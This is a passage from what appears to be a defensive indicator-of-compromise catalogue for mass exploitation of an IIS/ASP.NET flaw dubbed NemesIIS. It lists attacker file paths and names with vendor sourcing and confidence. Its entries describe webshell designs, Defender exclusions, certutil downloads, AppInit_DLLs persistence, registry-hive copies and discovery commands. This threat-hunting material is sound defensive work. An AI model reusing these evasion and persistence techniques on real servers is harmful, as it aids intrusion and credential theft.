- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: loader, staging_path; first-hand, confidence high; Unit 42 IOC table (honeypot: Unit 42's unpatched Exchange server, our reading of the 2026-12-13 update): MSBuild project file that loads the encryptor; Unit 42 says the staging files are deleted almost immediately. Vendor spelling `C:\ProgramData\DeviceHealth_<10 hex characters>\project.xml`.; first seen 2026-12-12; VARIANT: Lupovis, relaying r3nzsec, spells the same file `C:\ProgramData\DeviceHealth_<any>\project.xml` (vendor `DeviceHealth_*`); different precision, not a different artifact; SAME-EVENT?: Lupovis (via r3nzsec) (r3nzsec's 2026-12-12 Exchange trap case; see C-01)
- [Field Effect (via Unit 42 and Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: loader, staging_path; relayed, confidence medium; Field Effect relays Unit 42 and Sophos (Update 11 and IOC table): MSBuild project file of the Sorry loader, which decrypts the payload and loads it in memory.

### `C:\ProgramData\DeviceHealth_<10hex>\task.xml`

type: file_path · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: staging_path; first-hand, confidence high; Huntress (victim telemetry): task definition imported with `schtasks.exe /Create /XML`; the 10 hex characters match the task name. Vendor spelling `C:\ProgramData\DeviceHealth_[10 hex characters]\task.xml`.; first seen 2026-12-12
- [Field Effect (via Unit 42 and Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: staging_path; relayed, confidence medium; Field Effect relays Unit 42 and Sophos (Update 11 and IOC table): scheduled-task definition file of the Sorry loader.

### `C:\ProgramData\DeviceHealth_<any>\project.xml`

type: file_path · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: loader, staging_path; relayed, confidence medium; Lupovis relays researcher r3nzsec's timeline of an Exchange server r3nzsec runs as a trap: project files of the two `MSBuild.exe` processes that started as SYSTEM as children of `w3wp.exe` and ran the encryptor. Vendor spelling `C:\ProgramData\DeviceHealth_*\project.xml` (`<any>` stands for `*`); Lupovis also advises hunting for MSBuild project files there.; first seen 2026-12-12; VARIANT: Huntress and Unit 42 spell the same file `C:\ProgramData\DeviceHealth_<10hex>\project.xml`; different precision, not a different artifact; their spelling is the more specific match; SAME-EVENT?: Unit 42 (its 2026-12-12 Sorry intrusion on an Exchange server, its honeypot per its 2026-12-13 update; see C-01)

### `C:\ProgramData\DeviceHealth_marker_9ed200e6d1.txt`

type: file_path · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: marker; first-hand, confidence high; Huntress IOC table (Update #8 entries; vantage not stated): marker file for the same folder ID. Per Huntress's analysis the loader writes the user, then `payload=<assembly full name>` and OK once the type resolves, which Huntress reads as an operator status check.; first seen 2026-12-12

### `C:\ProgramData\DeviceHealth_marker_<10hex>.txt`

type: file_path · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: marker; first-hand, confidence high; Huntress (victim telemetry): marker file named in the staging record for a task. Vendor spellings `C:\ProgramData\DeviceHealth_marker_[10 hex characters].txt` (IOC table) and `C:\ProgramData\DeviceHealth_marker_<id>.txt` (Update #8 text).; first seen 2026-12-12; VARIANT: `DeviceHealth_marker_<10hex>.txt` (Field Effect via Unit 42 and Sophos, file name only)

### `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\WinComponent.lnk`

type: file_path · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: persistence; first-hand, confidence medium; Field Effect (victim telemetry, Variant E): all-users Startup shortcut to `winsvc.exe`; needs administrator rights.

### `C:\ProgramData\b\wx.exe`

type: file_path · clusters: [C-13](clusters/C-13-wx-hta-miner.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: miner; first-hand, confidence high; Acronis (endpoint telemetry): XMRig as saved by the wx operator, active from 11:20 UTC on 2026-12-10 (Acronis clustering confidence: high; ours: medium) and relaunched every 20 seconds by its batch supervisor; a comment in the operator's PowerShell poller says it is built to survive IIS app-pool recycles. On some servers the quarantine-and-redeploy loop ran more than a thousand times in under four hours.; first seen 2026-12-10

### `C:\ProgramData\netsvc`

type: file_path · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: staging_path; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "exclusion added by b.bat"): folder `b.bat` excludes from Microsoft Defender and installs `netsvc.exe` into.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: staging_path; first-hand, confidence medium; Huntress (victim telemetry, attacker commands in Update #3): folder a Monero-miner operator tried to exclude from Windows Defender, intended as its payload location.

### `C:\ProgramData\netsvc\netsvc.exe`

type: file_path · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload; first-hand, confidence high; Acronis (endpoint telemetry; IOC table): where `b.bat` saves the `netsrv.exe` payload; a loop restarts it every five seconds.

### `C:\ProgramData\pwsh.exe`

type: file_path · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: tool; first-hand, confidence high; Acronis (endpoint telemetry; IOC table "hidden copy of PowerShell"): copy of PowerShell that `b.bat` makes and hides.
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): staged by the mining operation linked to 180.71.194[.]241 (Acronis reports the same).

### `C:\ProgramData\windows-check-tools.exe`

type: file_path

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Datadog (vantage not stated): where the Go backdoor `1.exe` copies itself; a startup registry entry named `GoogleUpdeter` starts the backdoor at every logon and `watchdog.vbs` restarts it if killed.

### `C:\ProgramData\winsvc.exe`

type: file_path · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload, persistence; first-hand, confidence medium; Acronis (endpoint telemetry): where the WinWatchdog installer saves the implant `v8agent.exe`; the Run values, Startup shortcut and tasks start it.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload, persistence; first-hand, confidence medium; Field Effect (victim telemetry, Variant E, one server): saved copy of `v8agent.exe`, run and then given six persistence methods; Field Effect also advises looking for `winsvc.exe` in temporary folders.

### `C:\Users\Public\AGHelper_x64.exe`

type: file_path

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: tool; first-hand, confidence medium; Field Effect (victim telemetry, one server, hands-on): executable the threat actor ran several times from the world-writable `C:\Users\Public` after interactive discovery commands (`tasklist /svc`, `ipconfig /all`, `arp -a`, `net view /domain`) run one at a time through `w3wp.exe`; Field Effect does not describe the tool.

### `C:\Windows\SystemTemp\nemesis_url\main_<PID>.txt`

type: file_path · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: staging_path; first-hand, confidence high; Unit 42 IOC table (honeypot: Unit 42's unpatched Exchange server, our reading of the 2026-12-13 update): loader staging file; Unit 42 does not describe its contents.; first seen 2026-12-12; VARIANT: Huntress reports `C:\Windows\Temp\nemesis_url-main_<PID>.txt` (a file directly in `C:\Windows\Temp`) on Windows Server 2012 R2 hosts; likely reason: different hosts and Windows versions (newer Windows builds give SYSTEM processes `C:\Windows\SystemTemp` as their temp folder, our reading) or a different loader build; match both

### `C:\Windows\TEMP\o_<6alnum>.txt`

type: file_path · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: staging_path; first-hand, confidence medium; Huntress (victim telemetry, seen across many endpoints but not all): command-output file the loader writes and reads back through a web request; the same name appears in the IIS log read-back path. Vendor spelling `C:\Windows\TEMP\o_[a-z0-9]{6}.txt` (six lowercase letters or digits); the IOC CSV also carries a truncated `C:\Windows\TEMP\o_[6`.
- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: staging_path; first-hand, confidence medium; Rapid7 (telemetry from impacted customers): output file of the machine-key collection command; it was retrieved (Rapid7 does not say by whom). Vendor spelling `o_<6 chars>`, character set not given; the sample is `C:\WINDOWS\TEMP\o_yvsho6.txt`.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: staging_path; first-hand, confidence medium; Sophos (customer telemetry; Table 1, output files and markers that "may be useful for threat hunting"; the 2026-12-09 version also called generated names and markers random and "not useful indicators"): output file of the most common post-exploitation variant, in which `cmd.exe` under `w3wp.exe` ran discovery commands separated by `NEMESIIS<5alnum>00` to `03` markers (seen from 2026-12-09T08:51Z on more than 181 hosts in 149 organisations); also written to the NetworkService profile's temporary folder. Vendor spelling `o_<6 random characters>.txt` in `C:\Windows\Temp`, character set not given.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: staging_path; first-hand, confidence medium; Field Effect (victim telemetry): output file of an arithmetic check (Variant F) and of hands-on discovery commands run one at a time on one server. Vendor spelling "C:\Windows\TEMP\o_ followed by six random characters and .txt"; Field Effect does not give the character set.

### `C:\Windows\Temp\H_<6hex>\<any>.txt`

type: file_path · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: staging_path; first-hand, confidence medium; Unit 42 IOC table (honeypot: Unit 42's unpatched Exchange server, our reading of the 2026-12-13 update): loader staging files. Vendor spelling `C:\Windows\Temp\H_<6 hex characters>\*.txt` (`<any>` stands for the `*` wildcard). A short random folder pattern that other software could produce (our note).; first seen 2026-12-12

### `C:\Windows\Temp\KB<digits>.tmp`

type: file_path · ⚠ Do not block · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: staging_path; first-hand, confidence low; Huntress (victim telemetry): temporary file that `whoami` output is written to during code-execution checks. Vendor spelling `C:\Windows\Temp\KB<digits>.tmp`; the IOC CSV carries a truncated `C:\Windows\Temp\KB`. A KB-numbered temp file name can occur legitimately (our note).
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: staging_path; first-hand, confidence low; Field Effect (victim telemetry, Variant F): output file of a `whoami` check. Vendor spellings `C:\Windows\Temp\KB<digits>.tmp` (IOC table) and `c:\windows\temp\KB<digits>.tmp` (text). A KB-numbered temp file name can occur legitimately (our note).

### `C:\Windows\Temp\SvcTelemetry.dll`

type: file_path · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: payload, persistence; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): where the deployment tool downloads the DLL beacon with `certutil` before registering it under `AppInit_DLLs` with the signed-DLL requirement switched off; delivery attempts against one server.; first seen 2026-12-12T00:22Z; last seen 2026-12-12T16:14Z

### `C:\Windows\Temp\biont_status.log`

type: file_path · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence high; Acronis (sandbox detonation and victim telemetry): one of two status logs the WinWatchdog EDR killer writes; Acronis lists it for hunting. The name echoes Paragon's vulnerable driver `biontdrv.sys`, which the sandbox flagged among the dropped drivers (our note).; VARIANT: `biont_status.log` (Field Effect via researchers, file name only)

### `C:\Windows\Temp\cs_sync.exe`

type: file_path · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): tool of the fileless loader operator.

### `C:\Windows\Temp\gp.exe`

type: file_path

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: tool; first-hand, confidence medium; Huntress (victim telemetry, one incident): where `GodPotato-NET4.exe`, fetched with `certutil.exe`, was saved. The public GodPotato tool's saved path: a match means the tool, not NemesIIS.; SAME-EVENT?: Field Effect (via researchers) (Field Effect relays unnamed researchers in wording that matches this report; very likely the same incident, not a second one)
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table; vantage not stated): GodPotato. Matches Huntress's report (our reading). The public tool's saved path: a match means the tool, not NemesIIS.; SAME-EVENT?: Huntress (Field Effect's relay matches Huntress's report; very likely the same incident, not a second one)

### `C:\Windows\Temp\hdbnljaf<any>`

type: file_path · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium) · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: marker; first-hand, confidence high; Field Effect (victim telemetry): files the Filebin command lists eight seconds after starting the script, "which appears to be" a check that the script produced its output. Vendor spelling `hdbnljaf*` (files beginning `hdbnljaf`).; VARIANT: `%TEMP%\hdbnljaf-<8hex>` (Acronis; the infostealer's working folder, the same artifact at a different precision, our reading)

### `C:\Windows\Temp\nemesis_url-main_<PID>.txt`

type: file_path · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: staging_path; first-hand, confidence high; Huntress (victim telemetry, ransomware incidents on Windows Server 2012 R2): staging record written by code running in the IIS worker; it lists the work folder, the marker file, `admin=False` and the `schtasks.exe /Create` command, and the number is the IIS worker's PID. Vendor spelling `C:\Windows\Temp\nemesis_url-main_[PID].txt`.; first seen 2026-12-12; VARIANT: Unit 42 reports `C:\Windows\SystemTemp\nemesis_url\main_<PID>.txt` (a `nemesis_url` folder under `C:\Windows\SystemTemp`) on an Exchange server; likely reason: different hosts and Windows versions (newer Windows builds give SYSTEM processes `C:\Windows\SystemTemp` as their temp folder, our reading) or a different loader build; match both

### `C:\Windows\Temp\nms<digits>.txt`

type: file_path · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium) · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: staging_path; first-hand, confidence high; Acronis (endpoint telemetry; IOC table "tool markers"): output of the nms recon, which runs one command per request and reads each result back through the exploit (`whoami`, `hostname`, `set`, `appcmd list sites` under a `==SITES==` banner, `ipconfig`, then `systeminfo`, `tasklist` and `netstat -ano` chained), followed by a hunt for machine keys in both `machine.config` files, the web root, every `web.config` under `C:\inetpub` and the ASP.NET registry key.; first seen 2026-12-10

### `C:\Windows\Temp\p.ps1`

type: file_path · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload; first-hand, confidence medium; Acronis (endpoint telemetry): where the Filebin infostealer script was saved and run hidden; the script deletes itself after starting.; first seen 2026-12-09
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload; first-hand, confidence medium; Field Effect (victim telemetry): where the Filebin script was saved and run hidden with `-ep bypass`; on one server it compiled C# code in a temporary directory and listed saved Wi-Fi profiles with `netsh wlan show profiles`, which Field Effect calls consistent with credential discovery, not proof of theft.

### `C:\Windows\Temp\ps_7194d050.dat`

type: file_path · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: loader; first-hand, confidence high; Acronis (endpoint telemetry, one Asia-Pacific server): file run with `rundll32` and the export `PsRun` in the nms session; Acronis says the export name "suggests" an in-process PowerShell runner.; first seen 2026-12-10

### `C:\Windows\Temp\recon2.bat`

type: file_path · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): reconnaissance script of the fileless loader operator.

### `C:\Windows\Temp\svc.exe`

type: file_path

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload; first-hand, confidence medium; Field Effect (victim telemetry): intended download path of `cve.exe` (attempted, blocked).

### `C:\Windows\Temp\svchost.exe`

type: file_path · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (low)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: mining_pool; first-hand, confidence medium; Huntress (victim telemetry): Rust-based local Stratum relay, run with `--bypass` alongside the XMRig binary `nm-helper.exe` and pointed at MoneroOcean; Huntress counts this as a second, separate mining operator.; SAME-EVENT?: Field Effect (via researchers) (Field Effect relays unnamed researchers in wording that matches this report; very likely the same incident, not a second one)
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: loader; relayed, confidence medium; Field Effect relays unnamed researchers (Update 4 and IOC table; vantage not stated) in wording that matches Huntress's report (our reading): where the Rust-based Stratum relay was saved. `svchost.exe` in a temporary folder is also the name Field Effect's Base64-fragment upload decodes to.; SAME-EVENT?: Huntress (Field Effect's relay matches Huntress's report; very likely the same incident, not a second one)
- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence medium; Datadog (vantage not stated): where the exploit command saves the Polygon EtherHiding backdoor it downloads as `msedge.exe`. Vendor spelling `C:\windows\Temp\svchost.exe`. Huntress reports C-05's Rust Stratum relay at the same path, so a match alone does not say which (our note).

### `C:\Windows\Temp\zc<any>.txt`

type: file_path · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium) · ⚠ pattern, not a literal value

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: staging_path; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): output files of the fileless loader operator (Field Effect: `zc*.txt`).

### `C:\Windows\Temp\zcj_sam.hiv`

type: file_path · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: staging_path; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): file whose name is consistent with a copy of the SAM registry hive.

### `C:\Windows\Temp\zcj_sys.hiv`

type: file_path · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: staging_path; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): file whose name is consistent with a copy of the SYSTEM registry hive.

### `C:\Windows\Temp\zcs.exe`

type: file_path · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): tool of the fileless loader operator.

### `C:\Windows\WinSxS\<any>aspnet_webadmin<any>\default.aspx`

type: file_path · ⚠ Do not block · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: target; first-hand, confidence low; Huntress (exploit analysis and lab validation): stock ASP.NET Web Administration page in the WinSxS component store that the published exploit uses as its carrier; `w3wp.exe` reading it is one of Huntress's strongest host signals (see detections). IOC CSV spelling `C:\Windows\WinSxS...\aspnet_webadmin...\default.aspx`; Huntress's regex places the `aspnet_webadmin` folder directly under WinSxS. A legitimate Windows file.

### `C:\bootmgr.rox`

type: file_path

- [Field Effect (via Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays Sophos (IOC table; Sophos's ransomware report): Weaxor ransomware artifact, listed with new `svchost.<five characters>.exe` files in `C:\Windows\System32`.

### `C:\inetpub\wwwroot\default_jsbg.ashx`

type: file_path

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: webshell; first-hand, confidence high; Field Effect (victim telemetry): C# generic handler a PowerShell command tried to write into the web root; whether it was created is not established. It answers only POST requests with an `X-Correlation-ID` header derived from the host name and a hard-coded secret, AES- and XOR-encrypts commands and output, runs commands through `cmd.exe /C`, and returns every response as a fake IIS 404 page with the output in an HTML comment.

### `C:\inetpub\wwwroot\w<8hex>.aspx`

type: file_path · clusters: [C-08](clusters/C-08-endnmss-webshell-toolset.md) (medium) · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: webshell; first-hand, confidence medium; Field Effect (victim telemetry, attempted): single-line C# page that reads a Base64 command from request parameter `p`, runs it with `cmd.exe /c` (built from three fragments to avoid content matching) and writes the output; the name differs on every server. An endpoint policy blocking `certutil -decode` stopped the write, and file checks found no web shell. Vendor spelling `w<eight hex characters>.aspx`.

### `Config`

type: file_path · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: other; first-hand, confidence low; Huntress (victim telemetry): IIS subfolder where `_vti_<6hex>.aspx` keyed webshells were placed. A standard or common folder name: match only together with the webshell name.

### `aspnet_client`

type: file_path · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: other; first-hand, confidence low; Acronis (remediation advice): standard IIS folder to check, with the web roots, for unexpected `.aspx` files. A standard ASP.NET folder, so generic.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: other; first-hand, confidence low; Huntress (victim telemetry): IIS subfolder where `_vti_<6hex>.aspx` keyed webshells were placed. A standard or common folder name: match only together with the webshell name.

### `system_web`

type: file_path · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: other; first-hand, confidence low; Huntress (victim telemetry): IIS subfolder where `_vti_<6hex>.aspx` keyed webshells were placed. A standard or common folder name: match only together with the webshell name.

## file_name

### `.dsync_rs.cache`

type: file_name · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (medium)

- [Field Effect (via Blackpoint Cyber)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays Blackpoint Cyber (IOC table): TDGate artifact. Field Effect says the hash of its Variant D `nw.exe` matches Blackpoint's TDGate sample.

### `1.exe`

type: file_name · ⚠ Do not block

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence low; Datadog: name of the Go backdoor that the exploit command downloads and runs (folder not stated). A short generic name (our note).

### `<8hex>_svc.cmd`

type: file_name · clusters: [C-02](clusters/C-02-etherhiding-python-backdoor.md) (medium) · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: persistence; first-hand, confidence medium; Huntress (victim telemetry): randomly named CMD file used as persistence by the EtherHiding Python backdoor; `<8hex>` stands for eight hex characters.

### `<any>.q7x`

type: file_name · ⚠ pattern, not a literal value

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: webshell; relayed, confidence medium; Field Effect relays SOCRadar (vantage not stated): password-protected web shells with a custom `.q7x` extension registered in `web.config` to be processed as ASP.NET pages, which may evade searches limited to `.aspx`.

### `<any>.rox`

type: file_name · ⚠ pattern, not a literal value

- [Field Effect (via BleepingComputer)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays BleepingComputer (vantage not stated): extension of files renamed by Mallox ransomware run through NemesIIS on 2026-12-09. Vendor spelling "files renamed with a .rox extension". Update 11 reassigns the note and extension to Weaxor, relaying Sophos, which describes Mallox as Weaxor's precursor; earlier reporting had attributed them to Mallox.; first seen 2026-12-09

### `<any>.sorry`

type: file_name · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: marker; first-hand, confidence medium; Huntress (victim telemetry): extension the ransomware gives encrypted files, including IIS logs (`log.sorry`); the IOC table lists it as both `.sorry` and `*.sorry` (`<any>` stands for the original file name). Temporary names `.tmpab` and `.tmpac` appear during encryption.; first seen 2026-12-12
- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: marker; first-hand, confidence medium; Unit 42 (honeypot: its unpatched Exchange server): extension of encrypted files; each file is first written to a temporary `.tmpab` file (`.tmpac` for configuration files) and then renamed. Unit 42 lists it as `.sorry` and says the extension and the ransom note match the Sorry ransomware family, which emerged in 2026 (a family match, not an actor).; first seen 2026-12-12; last seen 2026-12-13; SAME-EVENT?: Lupovis (via r3nzsec) (r3nzsec's 2026-12-12 Exchange trap case; see C-01)
- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: marker; relayed, confidence medium; Lupovis relays researcher r3nzsec's timeline of an Exchange server r3nzsec runs as a trap: the first `.sorry` file appeared about 7 seconds after the first exploit request, and Windows logged 46,833 distinct `.sorry` file paths over the next 52 minutes. Vendor spelling `.sorry`.; first seen 2026-12-12; SAME-EVENT?: Unit 42 (its 2026-12-12 Sorry intrusion on an Exchange server, its honeypot per its 2026-12-13 update; see C-01)
